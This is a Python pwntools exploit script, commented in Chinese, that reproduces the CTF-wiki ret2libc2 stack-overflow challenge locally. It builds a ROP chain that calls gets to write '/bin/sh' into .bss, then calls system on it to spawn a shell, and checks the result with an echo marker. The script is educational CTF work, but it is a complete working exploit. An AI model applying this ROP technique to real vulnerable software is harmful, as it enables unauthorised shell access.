#!/usr/bin/env python3
"""阶段 4（ret2libc2）：先用 gets 写入 "/bin/sh"，再调用 system。

题目来源：
    https://github.com/ctf-wiki/ctf-challenges/tree/master/pwn/linux/user-mode/stackoverflow/ret2libc/ret2libc2
    SHA-256: dbad0d8698945060f287b6ffc685c6bb9802a6da04064e22af94771fad08b238

关键常量来自本仓库 cases/ret2libc2/analysis.md 中的静态分析与 GDB 实测：
    - gets 缓冲区 s 位于 ebp-0x6c，返回地址在 0x70
    - gets@plt    = 0x08048460
    - system@plt  = 0x08048490
    - pop ebx;ret = 0x0804843d
    - buf2（.bss）= 0x0804a080
    - 二进制中没有任何 "/bin/sh" 字符串

ROP 链：
    1. main ret -> gets@plt(buf2)，从第二个输入行把 "/bin/sh" 写入 buf2；
    2. gets 返回 -> pop ebx; ret，弹掉 gets 的参数 buf2；
    3. -> system@plt，参数为 buf2；
    4. system(buf2) -> system("/bin/sh")。

本脚本只启动本地题目进程，不连接任何外部服务。
"""

from __future__ import annotations

import argparse
import sys
import time
from pathlib import Path

from pwn import ELF, context, p32, process

CASE_DIR = Path(__file__).resolve().parent
DEFAULT_TARGET = CASE_DIR / "target" / "ret2libc2"

BUF_TO_SAVED_EBP = 0x6C
RET_OFFSET = BUF_TO_SAVED_EBP + 4  # 0x70
GETS_PLT = 0x08048460
SYSTEM_PLT = 0x08048490
POP_EBX_RET = 0x0804843D
BUF2 = 0x0804A080
FAKE_RET = 0xDEADBEEF  # system 返回后的占位地址


def build_payload() -> bytes:
    payload = b"A" * RET_OFFSET
    payload += p32(GETS_PLT) + p32(POP_EBX_RET) + p32(BUF2)
    payload += p32(SYSTEM_PLT) + p32(FAKE_RET) + p32(BUF2)
    return payload


def wait_for(io, needle: bytes, timeout: float, what: str) -> bool:
    try:
        data = io.recvuntil(needle, timeout=timeout)
    except EOFError:
        print(f"[!] 进程在等待{what}时意外结束（EOF）", file=sys.stderr)
        return False
    except Exception as exc:
        print(f"[!] 等待{what}时出错：{exc}", file=sys.stderr)
        return False
    if needle not in data:
        print(f"[!] 等待{what}超时（{timeout}s）", file=sys.stderr)
        return False
    return True


def run_check(io, timeout: float) -> bool:
    """向 system("/bin/sh") 启动的 shell 发送命令并核对输出。"""
    marker = b"STAGE4_LIBC2_OK_42"
    try:
        io.sendline(b"echo STAGE4_LIBC2_OK_$((40 + 2))")
    except (EOFError, OSError) as exc:
        print(f"[!] 发送验证命令失败（进程可能已退出）：{exc}", file=sys.stderr)
        return False
    except Exception as exc:
        print(f"[!] 发送验证命令时出错：{exc}", file=sys.stderr)
        return False
    try:
        out = io.recvuntil(marker, timeout=timeout)
    except EOFError:
        print("[!] shell 在返回标记前结束（EOF）", file=sys.stderr)
        return False
    except Exception as exc:
        print(f"[!] 读取 shell 输出时出错：{exc}", file=sys.stderr)
        return False
    if marker not in out:
        print(f"[!] 未在 {timeout}s 内看到 {marker.decode()}", file=sys.stderr)
        return False
    try:
        io.sendline(b"exit")
    except Exception:
        pass
    return True


def main() -> int:
    parser = argparse.ArgumentParser(description="ret2libc2 本地复现（阶段 4）")
    parser.add_argument(
        "--target",
        type=Path,
        default=DEFAULT_TARGET,
        help=f"题目二进制路径（默认：{DEFAULT_TARGET}）",
    )
    parser.add_argument("--check", action="store_true", help="非交互验证")
    parser.add_argument("--timeout", type=float, default=5.0, help="接收超时秒数")
    parser.add_argument(
        "--delay",
        type=float,
        default=0.3,
        help="发送 /bin/sh 后、验证命令前的等待秒数（避开父进程 stdio 缓冲）",
    )
    args = parser.parse_args()

    target = args.target.resolve()
    if not target.is_file():
        print(f"[!] 未找到题目文件：{target}", file=sys.stderr)
        print("[!] 请按 analysis.md 获取并校验题目。", file=sys.stderr)
        return 2

    try:
        context.binary = ELF(str(target), checksec=False)
    except Exception as exc:
        print(f"[!] 无法解析 ELF：{exc}", file=sys.stderr)
        return 2
    context.log_level = "info"
    if context.binary.arch != "i386":
        print(f"[!] 预期 i386，实际为 {context.binary.arch}", file=sys.stderr)
        return 2

    payload = build_payload()
    print(f"[*] payload 长度：{len(payload)} 字节")
    print(
        f"[*] gets@plt={GETS_PLT:#x}, system@plt={SYSTEM_PLT:#x}, "
        f"pop ebx={POP_EBX_RET:#x}, buf2={BUF2:#x}"
    )

    try:
        io = process([str(target)])
    except Exception as exc:
        print(f"[!] 启动本地题目进程失败：{exc}", file=sys.stderr)
        return 1

    try:
        if not wait_for(io, b"What do you think ?", args.timeout, "题目提示"):
            return 1
        try:
            io.sendline(payload)
        except (EOFError, OSError) as exc:
            print(f"[!] 发送 payload 失败（进程可能已退出）：{exc}", file=sys.stderr)
            return 1

        # 两次 gets 在同一进程、同一 stdin FILE 中：第二行即使被 main 的
        # gets 预读，也留在该 FILE 缓冲区，ROP 中的 gets 会接着读。
        try:
            io.sendline(b"/bin/sh")
        except (EOFError, OSError) as exc:
            print(f"[!] 发送 /bin/sh 失败（进程可能已退出）：{exc}", file=sys.stderr)
            return 1
        # 等 ROP gets 消费第二行并进入 system 后再发验证命令。system() 会
        # fork/exec 子 shell，父进程 stdio 缓冲中的命令不会被子进程看到。
        time.sleep(args.delay)

        if args.check:
            if run_check(io, args.timeout):
                print("[+] 验证通过：system(buf2) 执行了 echo STAGE4_LIBC2_OK_42")
                return 0
            print("[!] 验证失败：未确认 system('/bin/sh') 成功", file=sys.stderr)
            return 1

        io.interactive()
        return 0
    finally:
        io.close()


if __name__ == "__main__":
    raise SystemExit(main())
